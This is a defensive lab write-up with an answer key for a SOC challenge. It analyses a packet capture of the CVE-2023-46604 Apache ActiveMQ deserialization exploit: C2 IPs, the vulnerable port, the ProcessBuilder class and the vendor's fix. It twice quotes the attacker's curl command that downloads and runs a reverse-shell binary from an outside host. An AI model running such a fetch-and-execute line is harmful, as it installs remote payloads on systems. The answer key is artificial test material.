- Tags: #wireshark #CVE-2023-46604 #Apache-ActiveMQ #OpenWire

Investigate a Java deserialization vulnerability in Apache ActiveMQ that enables remote code execution through insecure class loading.
## Scenario

> During your shift as a tier-2 SOC analyst, you receive an escalation from a tier-1 analyst regarding a public-facing server. This server has been flagged for making outbound connections to multiple suspicious IPs. In response, you initiate the standard incident response protocol, which includes isolating the server from the network to prevent potential lateral movement or data exfiltration and obtaining a packet capture from the NSM utility for analysis. Your task is to analyze the pcap and assess for signs of malicious activity.

## Questions & Answers

Q1: By identifying the C2 IP, we can block traffic to and from this IP, helping to contain the breach and prevent further data exfiltration or command execution. Can you provide the IP of the C2 server that communicated with our server?

Answer: `146.190.21.92`

![](../../../zimage/Pasted%20image%2020250729202809.png)

Q2: Initial entry points are critical to trace the attack vector back. What is the port number of the service the adversary exploited?

Answer: `61616`

![](../../../zimage/Pasted%20image%2020250729202652.png)

![](../../../zimage/Pasted%20image%2020250729202742.png)

Q3: Following up on the previous question, what is the name of the service found to be vulnerable?

Answer: `Apache ActiveMQ`

- Port 61616 -> Apache ActiveMQ

Q4: The attacker's infrastructure often involves multiple components. What is the IP of the second C2 server?

Answer: `128.199.52.72`

```
curl -s -o /tmp/docker http://128.199.52.72/docker; chmod +x /tmp/docker; ./tmp/docker
```

![](../../../zimage/Pasted%20image%2020250729203356.png)

Q5: Attackers usually leave traces on the disk. What is the name of the reverse shell executable dropped on the server?

Answer: `docker`

```
curl -s -o /tmp/docker http://128.199.52.72/docker; chmod +x /tmp/docker; ./tmp/docker
```

Q6: What Java class was invoked by the XML file to run the exploit?

Answer: `java.lang.ProcessBuilder`

![](../../../zimage/Pasted%20image%2020250729203604.png)

Q7: To better understand the specific security flaw exploited, can you identify the CVE identifier associated with this vulnerability?

Answer: `CVE-2023-46604`

![](../../../zimage/Pasted%20image%2020250729211909.png)

Q8: The vendor addressed the vulnerability by adding a [validation step](https://github.com/apache/activemq/pull/1098/commits/3eaf3107f4fb9a3ce7ab45c175bfaeac7e866d5b) to ensure that only valid `Throwable` classes can be instantiated, preventing exploitation. In which **Java class** and **method** was this validation step added?

Answer: `BaseDataStreamMarshaller.createThrowable`

```
OpenWireUtil.validateIsThrowable(clazz);
```

![](../../../zimage/Pasted%20image%2020250729214502.png)

---